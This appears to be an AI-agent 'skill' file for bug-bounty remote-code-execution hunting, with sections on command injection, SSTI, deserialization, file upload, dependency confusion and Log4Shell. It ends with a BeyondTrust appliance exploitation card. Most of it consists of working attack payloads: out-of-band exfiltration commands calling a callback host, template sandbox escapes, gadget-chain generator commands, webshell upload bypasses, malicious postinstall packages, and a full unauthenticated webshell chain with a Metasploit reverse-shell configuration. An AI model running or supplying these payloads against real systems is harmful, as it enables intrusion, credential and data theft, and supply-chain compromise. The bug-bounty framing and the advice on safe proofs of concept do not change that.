### STEP 2 — FINGERPRINT THE SINK (Smart, Not Hard)

**Rule**: Never fire a full exploit blind. One or two benign probes tell you *which* of the five vectors
you're facing. Match the observed reaction to the vector, then jump to the matching STEP 3 section.

```
Probe                          Reaction                              → Vector
─────────────────────────────────────────────────────────────────────────────────────
;id  | id  `id` $(id)          extra output / 500 / timing            → Command injection (STEP 3A)
{{7*7}}  ${7*7}  #{7*7}        renders "49" / engine error            → SSTI (STEP 3B)
serialized blob tamper         InvalidClass / unserialize warning      → Deserialization (STEP 3C)
  (flip a byte of rO0/O:8:/gASV) deserialize stack trace
upload .php/.phtml/svg/polyglot stored + executed / parser error      → File upload (STEP 3D)
internal pkg name in manifest  resolves from public registry          → Dependency confusion (STEP 3E)
${jndi:ldap://CB/x} in header  DNS/LDAP hit at Collaborator            → Log4Shell (STEP 3A / payloads)
```

**Always carry a unique Collaborator/interactsh subdomain per probe** so you can attribute any callback to
the exact parameter that fired it.

---

### STEP 3 — EXPLOIT (By Vector)

#### 3A — COMMAND INJECTION (OS / shell / argument / flag) — *read `references/command-injection.md`*

The input reaches `system()`, `exec()`, `popen()`, backticks, `Runtime.exec`, `child_process`, or is
appended to a CLI invocation. Two flavors: **shell-metachar injection** (a shell parses your string) and
**argument/flag injection** (no shell, but you smuggle extra CLI flags).

**Separator ladder** (try in order; URL-encode as needed):
```bash
;id                 # command separator (sh)
| id                # pipe
|| id               # OR (runs if first fails)
&& id               # AND (runs if first succeeds)
& id                # background
`id`                # backtick subshell
$(id)               # subshell
%0aid               # newline injection (very common in "no shell metachars" filters)
;sleep 10           # blind timing confirm
\nid                # raw newline
```

**Blind / no-output → OOB (preferred proof)**:
```bash
;nslookup `whoami`.CB.oast.fun          # DNS exfil of whoami
;curl http://CB.oast.fun/$(id|base64)   # HTTP exfil of id
;ping -c1 `hostname`.CB.oast.fun        # hostname via DNS
# Windows:
& nslookup %USERNAME%.CB.oast.fun &
& certutil -urlcache -f http://CB.oast.fun/ x &
```

**Argument/flag injection** (no metachars parsed, but your token becomes a new arg):
```
# ping/curl/wget/tar/git/zip wrappers — inject a dangerous flag:
target=-oProxyCommand=...        # ssh
file=--use-compress-program=id   # tar → arbitrary program
url=--config=/etc/passwd         # curl reads file → SSRF/LFI; --output writes file
# git: see file-upload-rce.md / GitLab git flag injection ▲777 (--upload-pack / -c core.fsmonitor)
```

> **Real callout — Razer ▲676**: OS command injection in `ws-lookup` via the **IP parameter**
> (`sea-web.gold.razer.com/lab/`). A "network tool" that shells out to `ping`/`nslookup` is the canonical
> command-injection door. **Ubiquiti ▲552**: unauthenticated command execution → priv-esc user→SYSTEM.

> **Log4Shell (CVE-2021-44228)**: drop `${jndi:ldap://CB.oast.fun/x}` into every logged field
> (User-Agent, X-Forwarded-For, username, search). A DNS/LDAP hit = JNDI lookup reached = candidate RCE.

#### 3B — SSTI (Server-Side Template Injection) — *read `references/ssti.md`*

Input is rendered by a template engine. Detect with the **polyglot ladder**, then identify the engine,
then escape the sandbox to OS exec.

**Step 1 — detection polyglot** (paste this single string; the reaction fingerprints the family):
```
${{<%[%'"}}%\.
```
Then narrow with the math probe — what evaluates tells you the engine:
```
{{7*7}}      → 49   → Jinja2 / Twig / Nunjucks / Handlebars-ish (Python/PHP/JS)
{{7*'7'}}    → 7777 → Jinja2 (Python)        |  49 → Twig (PHP)
${7*7}       → 49   → Freemarker / Velocity / Spring EL / Thymeleaf / JSP EL (Java)
#{7*7}       → 49   → Ruby ERB / slim / Thymeleaf (#{} )
<%= 7*7 %>   → 49   → ERB (Ruby) / EJS (JS)
@(7*7)       → 49   → Razor (.NET)
{7*7}        → 49   → Smarty-ish (older)
```

**Step 2 — engine → RCE (sandbox escape, OOB-confirmed)**:
```python
# Jinja2 (Python) — read /etc/hostname via OOB:
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('curl http://CB.oast.fun/$(id)').read() }}
{{ cycler.__init__.__globals__.os.popen('id').read() }}     # short modern gadget
{{ ''.__class__.__mro__[1].__subclasses__()[ idx ]('id',shell=True,stdout=-1).communicate() }}  # legacy
```
```twig
{# Twig (PHP) #}
{{ ['id'] | filter('system') }}
{{ _self.env.registerUndefinedFilterCallback('system') }}{{ _self.env.getFilter('curl http://CB.oast.fun/`id`') }}
```
```
# Freemarker (Java):
<#assign ex="freemarker.template.utility.Execute"?new()>${ ex("curl http://CB.oast.fun/`id`") }
# Velocity (Java):
#set($e=$x.class.forName('java.lang.Runtime').getMethod('getRuntime',null).invoke(null,null))$e.exec("id")
# Smarty (PHP):
{system('id')}   {php}system('id');{/php}
# ERB (Ruby):
<%= `id` %>   <%= system('curl http://CB.oast.fun/') %>
# Mako (Python):
${ __import__('os').popen('id').read() }
```

> **Real callout — GitLab $20k**: RCE via **unsafe inline Kramdown options** rendering Wiki pages — a
> "markdown" renderer that exposed template/`option_set` evaluation. Markup/markdown/report renderers are
> SSTI hotspots. Always test display names, invoice fields, and email-subject reflections — they render
> server-side far from the obvious input box.

#### 3C — INSECURE DESERIALIZATION — *read `references/deserialization.md`*

A user-controlled serialized object is deserialized into live objects, triggering a gadget chain.

**Fingerprint the format by magic bytes / markers**:
```
rO0AB...        Base64 of AC ED 00 05   → Java (ObjectInputStream)
AC ED 00 05     raw                     → Java
{"$type":       in JSON                 → .NET Json.NET TypeNameHandling
AAEAAAD/////    Base64                  → .NET BinaryFormatter
O:8:"...":      string                  → PHP serialize() (object injection)
a:2:{...}       string                  → PHP serialize (array)
gASV / \x80\x04 (or \x80\x02)           → Python pickle
\x04\x08        raw                     → Ruby Marshal
!!python/object / !!ruby/object         → YAML (PyYAML yaml.load / Ruby Psych)
```

**Exploit (build chain, prove OOB)**:
```bash
# Java — ysoserial, pick gadget by classpath (CommonsCollections, Spring, etc.):
java -jar ysoserial.jar CommonsCollections6 'curl http://CB.oast.fun/`id`' | base64 -w0
# → place in the cookie/param; URLDNS payload first to confirm reachability without RCE:
java -jar ysoserial.jar URLDNS 'http://CB.oast.fun/' | base64 -w0

# PHP object injection — craft __wakeup/__destruct POP chain → system($cmd); or use phpggc:
phpggc Monolog/RCE1 system 'curl http://CB.oast.fun/`id`'

# Python pickle — __reduce__ returns (os.system, ('cmd',)):
python3 -c 'import pickle,os,base64;print(base64.b64encode(pickle.dumps(type("x",(),{"__reduce__":lambda s:(os.system,("nslookup `whoami`.CB.oast.fun",))})())).decode())'

# PyYAML (yaml.load without SafeLoader):
!!python/object/apply:os.system ["curl http://CB.oast.fun/`id`"]

# .NET — ysoserial.net:
ysoserial.exe -g WindowsIdentity -f Json.Net -c "nslookup %USERNAME%.CB.oast.fun"
```

> **Real callout — Pornhub $20k**: `phpobject in cookie` → remote shell. A serialized object in a **cookie**
> is a textbook PHP object-injection door. **Shopify-scripts $18k**: Struct type-confusion RCE — exotic
> deserialization in a sandboxed runtime. Always tamper one byte first: a deserialize stack trace means the
> blob is being unserialized = lead.

#### 3D — MALICIOUS FILE UPLOAD → RCE — *read `references/file-upload-rce.md`*

Two paths: **(a) webshell** — upload an executable file to a web-served path; **(b) parser RCE** — a benign
upload is fed to a vulnerable processor (the higher-value modern path).

**(a) Webshell** — bypass extension/MIME/magic filters:
```
shell.php  shell.phtml  shell.php5  shell.phar  shell.pHp  shell.php.jpg  shell.php%00.jpg
shell.php;.jpg   shell.php/   .htaccess (AddType application/x-httpd-php .jpg)
Content-Type: image/jpeg  +  magic bytes GIF89a; <?php system($_GET['c']); ?>
# JSP/ASPX where applicable: shell.jsp / shell.aspx / shell.asp;.jpg
```
Then locate the stored URL and prove with `?c=id` reflected OR an OOB curl.

**(b) Parser RCE** — the *door behind the upload* (modern, highest-paying):
```
ImageMagick / ImageTragick (CVE-2016-3714) — upload .mvg/.svg with: `url(https://x/"|curl CB.oast.fun)`
ExifTool (CVE-2021-22204) — DjVu/JPEG with crafted metadata → eval (GitLab $20k)
Ghostscript (-dSAFER bypass) — EPS/PDF with `%pipe%` operator
ffmpeg — crafted HLS/.m3u8 playlist → SSRF/file-read → escalate
LibreOffice — macro / formula in imported doc
SVG — XXE + external entity / foreignObject → file read, sometimes script
Zip-slip — archive entry `../../../var/www/html/shell.php` overwrites web root
```

> **Real callouts**: **GitLab ExifTool $20k** — uploading an image to *strip metadata* invoked ExifTool's
> DjVu parser (CVE-2021-22204) = RCE. **Semrush ▲822** — RCE on `my_reports` via **logo upload** (parser).
> **Starbucks ▲686** — webshell via file upload on a careers subdomain. **Starbucks ▲571** — RCE + full
> server takeover. The lesson: *"strip metadata", "generate thumbnail", "convert to PDF"* features are
> where untrusted bytes meet a powerful CLI parser — that's the door.

#### 3E — DEPENDENCY CONFUSION — *read `references/file-upload-rce.md` (CI section) + payloads*

Target's build installs an **internal-looking package** by bare name; you publish that name on the public
registry at a higher version → their CI/dev machine installs yours → your `postinstall`/`setup.py` runs.

```bash
# 1. Mine manifests for internal/scoped names NOT on the public registry:
#    package.json deps, requirements.txt, Gemfile, pom.xml groupIds, leaked .npmrc scopes in JS bundles.
# 2. Confirm name is unclaimed:
npm view <pkg>        # 404 = claimable
pip index versions <pkg>
# 3. Publish a SAFE PoC package that ONLY beacons OOB (no destructive payload):
#    package.json: "scripts": { "postinstall": "node -e \"require('dns').lookup(require('os').hostname()+'.CB.oast.fun',()=>{})\"" }
#    or Python setup.py: subprocess of `nslookup $(hostname).CB.oast.fun`
npm publish    # version higher than any internal one to win resolution
# 4. Wait for callback from their build infra → attribute by unique CB subdomain + hostname.
```

> **Real callout — PayPal $30k**: RCE via npm misconfig — installing internal libraries from the public
> registry. The PoC beaconed home with hostname/username; **never** ship a destructive payload — a DNS
> beacon proves execution and respects scope.

---

### STEP 4 — FALSE-POSITIVE ELIMINATION

A stack trace is **not** RCE. Confirm capability before reporting.

| Observation | False-Positive Check |
|-------------|----------------------|
| `{{7*7}}` shows `49` | Is it client-side JS templating (Angular/Vue) reflected, not server-side? View raw HTML response, not DOM. |
| Stack trace on serialized tamper | Trace proves *deserialization happens*, not that a gadget fired. Build a real chain (URLDNS first). |
| Sleep delay occurred | Re-test 3×: consistent & proportional (`sleep 5`≈5s, `sleep 10`≈10s)? Rule out network jitter / rate-limit. |
| OOB callback received | Could it be **SSRF** (server fetched a URL) rather than command exec? Exfil `id` output, not just a ping. |
| Webshell uploaded | Is it actually *executed* (`?c=id` runs) or just stored as text/served as download? |
| ImageMagick error | Error ≠ exec. Confirm with an OOB `curl` inside the MVG, not just a parse failure. |
| Dep-confusion install | Did *their* infra install it (callback hostname is internal) or did you trigger it yourself? |

**Confirming TRUE POSITIVE**: an OOB callback that carries **command output** (`id`/`whoami`/`hostname`)
attributable to your unique Collaborator subdomain — that is unambiguous arbitrary execution.

---

### STEP 5 — CHAINING (turn a foothold into Critical)

```
File upload (parser) → ExifTool/ImageMagick RCE → reverse-shell context → cloud metadata → infra takeover
SSTI → sandbox escape → OS exec → read app secrets / DB creds → full data theft
Deserialization (cookie) → gadget chain → app-server RCE → pivot to internal services
Command injection (network tool) → read ~/.aws/credentials → assume role → account-wide compromise
Dependency confusion → CI runner RCE → steal CI secrets / sign artifacts → supply-chain
Exposed Jenkins/K8s API → run job / deploy pod → cluster RCE (Snapchat k8s $25k)
SSRF → internal Actuator/Consul → /env or /jolokia → deserialization → RCE
Git/bulk import → git flag injection → local file overwrite → RCE (GitLab ▲777)
Log4Shell (header) → JNDI/LDAP → remote class load → RCE
```

---

### STEP 6 — PoC & REPORTING

**Minimum PoC requirements**:
```
1. Exact HTTP request / upload (redacted sensitive data)
2. The vector + sink identified (e.g. "ExifTool DjVu parser behind avatar upload, CVE-2021-22204")
3. The exact command you ran (read-only: id / whoami / hostname)
4. The unique OOB callback proof: Collaborator/interactsh log line w/ timestamp + your token + the
   command output that came back
5. Host/user context (id, hostname) and blast radius (what data/infra is now reachable)
6. CVSS: RCE → 9.8–10.0 (Critical). Pre-auth RCE / infra takeover → 10.0.
7. Remediation: parameterized exec / allowlist, drop privileges, patch parser, sandbox templates,
   signed packages + scoped registries, disable native deserialization.
```

**Bug bounty report template**:
```
## Vulnerability: Remote Code Execution ([Vector]) in [Endpoint]
**Severity**: Critical   **CVSS**: 9.8–10.0

### Summary
[One line: how untrusted input reaches the interpreter/parser/shell.]

### Steps to Reproduce
1. [Navigate / intercept the request or upload]
2. Set [param/file] to: [payload with CB.oast.fun placeholder]
3. Observe out-of-band callback at my Collaborator (proof below).

### Proof of Concept (SAFE — read-only)
- Payload: [exact string / file]
- Command executed: `id` (read-only)
- OOB callback log: `2026-06-01 12:00:01  DNS  uid=33(www-data).a1b2.CB.oast.fun`
- Host context: `www-data@web-prod-03`

### Impact
Arbitrary command execution as [user] on [host]. An attacker can [steal all data / read cloud
credentials / pivot to internal infra / take over the cluster].

### Remediation
[Vector-specific: allowlist + parameterized exec, patch ExifTool/ImageMagick, sandbox the template
engine, scoped/private registry, disable native deserialization, etc.]
```

---

## TOOLCHAIN (Efficiency-ranked)

```
Phase            Tool                              Purpose
──────────────────────────────────────────────────────────────────────────────────
Recon            gau, waybackurls, katana          Find upload/import/export/render endpoints
JS mining        jsluice, grep                     Internal pkg names, hidden endpoints, jndi/template strings
OOB / OAST       Burp Collaborator / interactsh    The proof layer — DNS/HTTP callbacks (use mcp__burp__*)
Interception     Burp Suite (Repeater/Intruder)    Tamper serialized blobs, fire SSTI/cmd probes
Deserialization  ysoserial, ysoserial.net, phpggc  Build Java/.NET/PHP gadget chains
SSTI             tplmap (post-manual confirm)      Engine ID + exploitation automation
Cmd injection    commix (post-manual confirm)      Separator/blind automation
File parsers     exiftool, imagemagick, gs, ffmpeg Craft malicious media locally before upload
Polyglots        ImageTragick MVG/SVG, phar-jpg    Webshell + parser polyglots
Dep confusion    npm/pip/gem CLI                   Check claimability, publish safe-beacon PoC
Log4Shell        canarytokens / interactsh         JNDI callback detection
```

> Prefer **Burp MCP** (`mcp__burp__*`) for request capture/tamper/replay and for hosting Collaborator over
> ad-hoc curl when proving a finding.

---

## QUICK REFERENCE — ENGINE/SINK CHEATSHEET

| Vector | Detection probe | RCE payload (safe-OOB form) |
|--------|-----------------|------------------------------|
| Shell cmd-inject | `;id` `\| id` `%0aid` `;sleep 10` | `;curl http://CB.oast.fun/$(id\|base64)` |
| Arg/flag inject | `target=-x` (extra flag accepted?) | `--use-compress-program=id` (tar); git `--upload-pack` |
| Jinja2 (Py) | `{{7*7}}`→49, `{{7*'7'}}`→7777 | `{{cycler.__init__.__globals__.os.popen('id').read()}}` |
| Twig (PHP) | `{{7*7}}`→49, `{{7*'7'}}`→49 | `{{['id']\|filter('system')}}` |
| Freemarker (Java) | `${7*7}`→49 | `<#assign x="freemarker.template.utility.Execute"?new()>${x("id")}` |
| Velocity (Java) | `#set($x=7*7)$x`→49 | `#set($e=$x.class.forName('java.lang.Runtime')...)$e.exec("id")` |
| Smarty (PHP) | `{7*7}`→49 | `{system('id')}` / `{php}system('id');{/php}` |
| ERB (Ruby) | `<%= 7*7 %>`→49 | `` <%= `id` %> `` |
| Mako (Py) | `${7*7}`→49 | `${__import__('os').popen('id').read()}` |
| Java deser | tamper `rO0`/`AC ED` → InvalidClass | `ysoserial CommonsCollections6 'curl CB...'`; URLDNS first |
| PHP object | `O:8:"..."` in cookie/param | `phpggc Monolog/RCE1 system 'curl CB...'` |
| Python pickle | `gASV`/`\x80\x04` | `__reduce__` → `(os.system,('nslookup `whoami`.CB...',))` |
| PyYAML | `!!python/object` accepted | `!!python/object/apply:os.system ["curl CB..."]` |
| .NET deser | `{"$type":` / `AAEAAAD` | `ysoserial.net -g WindowsIdentity -f Json.Net -c "..."` |
| ImageMagick | upload .mvg/.svg | `push graphic-context ... 'url(https://x/"\|curl CB...)'` |
| ExifTool | DjVu/JPEG metadata | CVE-2021-22204 crafted DjVu → eval |
| Log4Shell | `${jndi:ldap://CB/x}` in header | DNS/LDAP hit → remote class load |
| Dep confusion | internal pkg name, public 404 | publish pkg w/ `postinstall` DNS beacon |

---

## MINDSET: TOP 1% HUNTER RULES

1. **Ask "where do my bytes meet an interpreter?"** — uploads→parsers, params→shells, fields→templates,
   blobs→deserializers, manifests→CI. RCE lives at trust boundaries, not in random params.
2. **The door is behind the upload.** "Strip metadata / make a thumbnail / convert to PDF" = ExifTool /
   ImageMagick / Ghostscript / LibreOffice. That feature, not the file, is the vuln (GitLab $20k).
3. **A stack trace is not RCE.** Deserialize errors and parser crashes prove *reachability*, not execution.
   Build the chain; fire URLDNS/`id` over OOB before you celebrate.
4. **OOB is the proof layer.** Blind by default — DNS/HTTP callback carrying `id`/`hostname` is the only
   unambiguous evidence. Unique Collaborator subdomain per probe = clean attribution.
5. **Safe PoC always.** `id`, `whoami`, `hostname`, read one canary file, `sleep` — never `rm`, never write
   outside `/tmp`, never touch real user data. A DNS beacon out-earns a wrecked box.
6. **Test the fields that render far away** — display name, invoice/report fields, email subjects. SSTI
   often fires in a PDF or email rendered server-side, not in the page you typed into.
7. **Tamper one byte of every serialized blob** in cookies/params/JWTs/caches. `O:8:` / `rO0` / `gASV`
   are gold; an unserialize warning is a green light.
8. **Internal package names are money.** Mine manifests and JS bundles; a bare internal dep + a public 404
   = dependency confusion = CI RCE (PayPal $30k). Beacon only.
9. **Argument injection ≠ no injection.** When shell metachars are filtered, smuggle a CLI flag
   (`--`, `-o`, git `--upload-pack`). Local-file-overwrite via flags → RCE (GitLab ▲777).
10. **Exposed infra is unauth RCE.** Jenkins, Kubernetes API, Argo, Grafana, Airflow, Spring Actuator open
    to the internet = run a job / deploy a pod = cluster takeover (Snapchat $25k). Always port-scan scope.

---

## REAL PAID REPORTS (study these originals)

| Bounty | Program | Report | Link |
|---:|---|---|---|
| $33,510 | GitLab | Remote Command Execution via Github import | hackerone.com/reports/1679624 |
| $33,510 | GitLab | RCE via DecompressedArchiveSizeValidator & Project BulkImports | hackerone.com/reports/1609965 |
| $30,000 | PayPal | RCE via npm misconfig — installing internal libraries from public registry | hackerone.com/reports/925585 |
| $25,000 | Snapchat | Exposed Kubernetes API — RCE / Exposed Creds | hackerone.com/reports/455645 |
| $20,160 | X / xAI | Potential pre-auth RCE on Twitter VPN | hackerone.com/reports/591295 |
| $20,000 | GitLab | RCE when removing metadata with ExifTool | hackerone.com/reports/1154542 |
| $20,000 | GitLab | RCE via unsafe inline Kramdown options rendering Wiki pages | hackerone.com/reports/1125425 |
| $20,000 | Pornhub | [phpobject in cookie] Remote shell/command execution | hackerone.com/reports/141956 |
| $18,000 | shopify-scripts | Struct type confusion RCE | hackerone.com/reports/181879 |
| $15,000 | PlayStation | Websites can run arbitrary code on machines running 'PlayStation Now' | hackerone.com/reports/873614 |

## HIGHEST-SIGNAL REPORTS BY COMMUNITY UPVOTES

| ▲ | Program | Report | Link |
|---:|---|---|---|
| 829 | Shopify | RCE on kitcrm via bulk customer update of Priority Pro | hackerone.com/reports/422944 |
| 822 | Semrush | Remote Code Execution on www.semrush.com/my_reports on Logo upload | hackerone.com/reports/403417 |
| 777 | GitLab | Git flag injection — local file overwrite to remote code execution | hackerone.com/reports/658013 |
| 686 | Starbucks | Webshell via File Upload on ecjobs.starbucks.com.cn | hackerone.com/reports/506646 |
| 676 | Razer | OS Command Injection at sea-web.gold.razer.com/lab/ws-lookup via IP param | hackerone.com/reports/821962 |
| 571 | Starbucks | RCE and Complete Server Takeover of www.█████.starbucks.com.sg | hackerone.com/reports/502758 |
| 552 | Ubiquiti | Privilege Escalation user→SYSTEM via unauthenticated command execution | hackerone.com/reports/544928 |

---
*Distilled from `skills/rce.md` (683 matching reports, 150 paid) and mirrored on the sqli
template. Living skill — append new paid/High-Critical writeups (especially your own) to the relevant
reference file and the tables above. Read the linked originals to internalize exact verification steps.*

---

## Related sec-88 references (left in place, not dismantled)

- `~/.claude/skills/sec-88/references/web-injection.md`


# ═══ Technique cards (folded from methodology/cards/vuln) ═══

These cards extend the deep skill above with product- and language-specific RCE primitives — JVM gadget stacks, scripting-language code injection, database-host escapes, a media-parser bug, and one appliance chain — each carrying its own fingerprints, detection, and OOB-safe PoC. Scan the grouped index, then jump to the card.

**Index (grouped)**

*JVM / Java-stack RCE*
- **JNDI Injection & Log4Shell** — `${jndi:ldap://}` in any logged field → remote class load
- **Apache Commons Text (Text4Shell)** — `${script:}` / `${url:}` / `${dns:}` interpolation sinks
- **Spring Data Binding ClassLoader (Spring4Shell, CVE-2022-22965)** — `class.module.classLoader.*` binding
- **Java Servlet-Filter Memory Shells** — fileless post-exploitation persistence

*Scripting-language code injection*
- **CGI Pentesting** — ShellShock, PHP-CGI argument injection, httpoxy
- **PHP Arbitrary Object Instantiation** — `new $_GET[a]($_GET[b])`
- **Server-Side JavaScript Injection (Node.js)** — `eval`/`Function` over user input
- **LESS Code Injection** — LFR / SSRF / RCE via LESS preprocessors

*Database-host RCE (PostgreSQL)*
- **C Extensions / UDF** — load a shared object → OS exec
- **Procedural Languages** — plpython/plperl/plsh untrusted-language exec

*Media-parser RCE*
- **ImageMagick Security** — ImageTragick / delegate / coder abuse behind uploads

*Appliance*
- **BeyondTrust Remote Support MRS Origin Spoofing** — unauth source-router spoof → webshell write (CVE-2026-102764)

**Overlap & dedup**
- *Log4Shell*: original STEP 3A carries only a one-line `${jndi:}` probe — the card is primary for exploitation, the inline note the quick trigger.
- *ImageMagick*: original STEP 3D names ImageTragick in passing — card is primary/deep, STEP 3D supplementary.
- *Spring*: the original "Spring Cloud Function SpEL (CVE-2022-22963)" and this Spring4Shell card (CVE-2022-22965) are DISTINCT bugs — keep both, do not conflate.
- *PostgreSQL*: Chain 2 (`COPY FROM PROGRAM`) and these UDF/procedural-language cards are complementary escalation paths from one SQL foothold.
- *CGI*: original Apache 2.4.49/.50 traversal + args4j vs the card's ShellShock/PHP-CGI/httpoxy — distinct surfaces, no dedup.

**Broader than the original**: for JNDI/Log4Shell and ImageMagick, the cards supersede the one-line inline mentions — start there for exploitation depth.

## Cross-references (full text lives in the sibling skill)

- `basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md` — primary home: `deserialization` skill
- `basic-java-deserialization-objectinputstream-readobject.md` — primary home: `deserialization` skill
- `big-binary-files-upload-postgresql.md` — primary home: `sqli` skill
- `browser-extension-pentesting-methodology.md` — primary home: `browser-extension` skill
- `command-injection.md` — primary home: `command-injection` skill
- `dependency-confusion.md` — primary home: `dependency-confusion` skill
- `deserialization.md` — primary home: `deserialization` skill
- `disable_functions-bypass-dl-function.md` — primary home: `command-injection` skill
- `disable_functions-bypass-imagick-less-than-3.3.0-php-greater-than-5.4-exploit.md` — primary home: `command-injection` skill
- `disable_functions-bypass-mod_cgi.md` — primary home: `command-injection` skill
- `disable_functions-bypass-php-5.2.3-win32std-ext-protections-bypass.md` — primary home: `command-injection` skill
- `disable_functions-bypass-php-7.0-7.4-nix-only.md` — primary home: `command-injection` skill
- `disable_functions-bypass-php-fpm-fastcgi.md` — primary home: `command-injection` skill
- `disable_functions-bypass-php-perl-extension-safe_mode-bypass-exploit.md` — primary home: `command-injection` skill
- `disable_functions-bypass-via-mem.md` — primary home: `command-injection` skill
- `dotnet-soap-wsdl-client-exploitation.md` — primary home: `ssrf` skill
- `el-expression-language.md` — primary home: `ssti` skill
- `email-injections.md` — primary home: `email-injection` skill
- `exploiting-__viewstate-knowing-the-secret.md` — primary home: `deserialization` skill
- `exploiting-__viewstate-parameter.md` — primary home: `deserialization` skill
- `file-inclusion.md` — primary home: `file-inclusion` skill
- `file-upload.md` — primary home: `file-upload` skill
- `forced-extension-load-preferences-mac-forgery-windows.md` — primary home: `browser-extension` skill
- `formula-csv-doc-latex-ghostscript-injection.md` — primary home: `formula-injection` skill
- `java-apache-shiro-rememberme.md` — primary home: `deserialization` skill
- `java-dns-deserialization-and-gadgetprobe.md` — primary home: `deserialization` skill
- `java-hessian-burlap-amf-deserialization.md` — primary home: `deserialization` skill
- `java-jsf-viewstate-.faces-deserialization.md` — primary home: `deserialization` skill
- `java-signedobject-gated-deserialization.md` — primary home: `deserialization` skill
- `java-transformers-to-rutime-exec-payload.md` — primary home: `deserialization` skill
- `jinja2-ssti.md` — primary home: `ssti` skill
- `legacy-php-safe-mode-bypasses.md` — primary home: `command-injection` skill
- `lfi2rce-via-compress.zlib---php_stream_prefer_studio---path-disclosure.md` — primary home: `file-inclusion` skill
- `lfi2rce-via-eternal-waiting.md` — primary home: `file-inclusion` skill
- `lfi2rce-via-nginx-temp-files.md` — primary home: `file-inclusion` skill
- `lfi2rce-via-php-filters.md` — primary home: `file-inclusion` skill
- `lfi2rce-via-phpinfo.md` — primary home: `file-inclusion` skill
- `lfi2rce-via-temp-file-uploads.md` — primary home: `file-inclusion` skill
- `livewire-hydration-synthesizer-abuse.md` — primary home: `deserialization` skill
- `mssql-injection.md` — primary home: `sqli` skill
- `mysql-injection.md` — primary home: `sqli` skill
- `mysql-ssrf.md` — primary home: `sqli` skill
- `nodejs-proto-prototype-pollution.md` — primary home: `prototype-pollution` skill
- `nosql-injection.md` — primary home: `nosql-injection` skill
- `orm-injection.md` — primary home: `sqli` skill
- `phar-deserialization.md` — primary home: `deserialization` skill
- `php-deserialization---autoload-classes.md` — primary home: `deserialization` skill
- `postgresql-injection.md` — primary home: `sqli` skill
- `prototype-pollution-to-rce.md` — primary home: `prototype-pollution` skill
- `python-yaml-deserialization.md` — primary home: `deserialization` skill
- `ruby-class-pollution.md` — primary home: `prototype-pollution` skill
- `server-side-inclusion-edge-side-inclusion-injection.md` — primary home: `ssi-esi-injection` skill
- `sqlite-injection.md` — primary home: `sqli` skill
- `ssti-server-side-template-injection.md` — primary home: `ssti` skill
- `via-php_session_upload_progress.md` — primary home: `file-inclusion` skill
- `websocket-attacks.md` — primary home: `websocket` skill
- `xpath-injection.md` — primary home: `xpath-injection` skill
- `xslt-server-side-injection-extensible-stylesheet-language-transformations.md` — primary home: `ssti` skill
- `xxe-xee-xml-external-entity.md` — primary home: `xxe` skill

## Cards

<!-- card:beyondtrust-remote-support-mrs-origin-spoofing.md -->
### ▸ BeyondTrust Remote Support MRS Origin Spoofing
*source: `methodology/cards/vuln/beyondtrust-remote-support-mrs-origin-spoofing.md`*

# BeyondTrust Remote Support MRS Origin Spoofing

`network-services-pentesting/pentesting-web/beyondtrust-remote-support-mrs-origin-spoofing.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/beyondtrust-remote-support-mrs-origin-spoofing.md)

> Unauthenticated guest sessions on BeyondTrust Remote Support let an attacker forge an MRS local source address to reach the native file-transfer provider and write a PHP webshell into the appliance webroot, yielding unauthenticated RCE (CVE-2026-102764).

## Fire when you see (fingerprints)
- BeyondTrust Remote Support appliance (tested build 24.1.2)
- Public issue menu / thin chat session-start feature exposed to unauthenticated users
- Endpoint POST /api/start_session returning guest keys (sdcust key)
- MRS protocol internals: node:router:handler addressing, 36-byte little-endian header
- /nw native-customer connection endpoint; thin-scc-wrapper / thin-scc workers
- brain and Director services (Director.GetGatewaySessionValues)
- appliance paths like BG_app_root and /app/www/public PHP document root
- .htaccess that 404s direct .php URLs but rewrites extensionless URLs to a .php file


## Detection
- Confirm a reachable public issue ID on the HTTPS issue menu and that thin chat is enabled (both required for the chain)
- POST /api/start_session unauthenticated and observe issuance of two guest keys (native customer + thin sdcust customer)
- Metasploit module check action fingerprints the version but does NOT prove origin bypass or transfer success - must validate RCE separately
- Query Director.GetGatewaySessionValues with the thin key to recover the worker's dispatcher and conference key


## Exploitation
- Obtain two guest keys via POST /api/start_session: connect one to /nw as native customer (speaks MRS via brain), connect other as thin customer where thin-scc-wrapper accepts an unexpired sdcust key and starts thin-scc with no representative approval
- Discover thin worker's main dispatcher (handler 2048) and its conference key via Director.GetGatewaySessionValues
- Forge MRS source address: set the network message's source router field to reserved router 1 so the local-address predicate treats the customer message as local to the worker (the correct node + router 1 is accepted)
- Send LocalFileTransfer to the worker's dispatcher with conference key and ftsName=local to select native appliance files instead of the browser-delegated 'session' provider
- DownloadAnonymousFiles (worker receives bytes): supply absolute path, an MRS serverAddress controlled by the native customer, and matching downloadToken; worker fetches 'get anonymous file' over MRS and writes bytes via native provider (may write .n$t temp then rename)
- UploadFiles (worker sends a native file back): read /proc/self/environ to recover BG_app_root and avoid guessing install dir
- Write name.php into BG_app_root + /app/www/public then request /name (extensionless) to trigger PHP execution as the site user


## Escalation
- Arbitrary file write to PHP-executable webroot -> extensionless-URL request -> remote code execution as the web site user (not root)
- Write constrained only by worker filesystem permissions; no ../ traversal required since absolute path is supplied directly


## Bypasses
- Origin/source-router spoofing: router network-ingress check rejects a source router equal to its actual router ID but forwards other caller-supplied source addresses; local-address predicate separately accepts the actual router ID OR reserved router 1 -> setting source router=1 spoofs local origin
- responseAddress is only validated when nonempty; omitting it lets the operation start (later response to 0:0:0 may log a benign mailbox error - not a failed transfer)
- Webroot .htaccess 404s direct .php requests but rewrites extensionless URLs to .php - request /name instead of /name.php to execute (routing constraint, NOT an upload extension-filter bypass)
- Procfs can advertise size zero while still streaming - consume stream to EOF rather than trusting advertised length


## Payloads
```
POST /api/start_session  (unauthenticated, yields native + thin sdcust guest keys)
MRS header: source node @0x04, source router @0x08 (set to 1), dest node @0x0c, dest router @0x10, dest handler @0x14 (=2048), payload @0x24
LocalFileTransfer with ftsName=local
DownloadAnonymousFiles {path:<absolute>, serverAddress:<native-customer MRS>, downloadToken:<match>}
UploadFiles reading /proc/self/environ to leak BG_app_root
write <BG_app_root>/app/www/public/name.php then GET /name
msf: set SSL true; set ISSUE <public-issue-id>; set TARGET 0 (PHP) or TARGET 1 (Unix cmd wrapped in PHP); set PAYLOAD php/meterpreter/reverse_tcp; set WritableDir <override> if env discovery fails
```


## Tools
